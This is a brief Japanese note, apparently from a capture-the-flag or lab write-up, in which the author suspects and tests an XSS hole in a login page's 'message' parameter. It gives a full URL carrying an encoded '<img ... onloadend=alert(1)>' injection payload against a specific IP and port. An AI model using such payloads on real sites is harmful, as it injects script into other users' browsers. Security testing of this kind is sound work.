
messageにXSS脆弱性があるはず、と思って探す。

http://165.227.224.55:30492/login?message=%3Cimg%20src=validimage.png%20onloadend=alert(1)%3E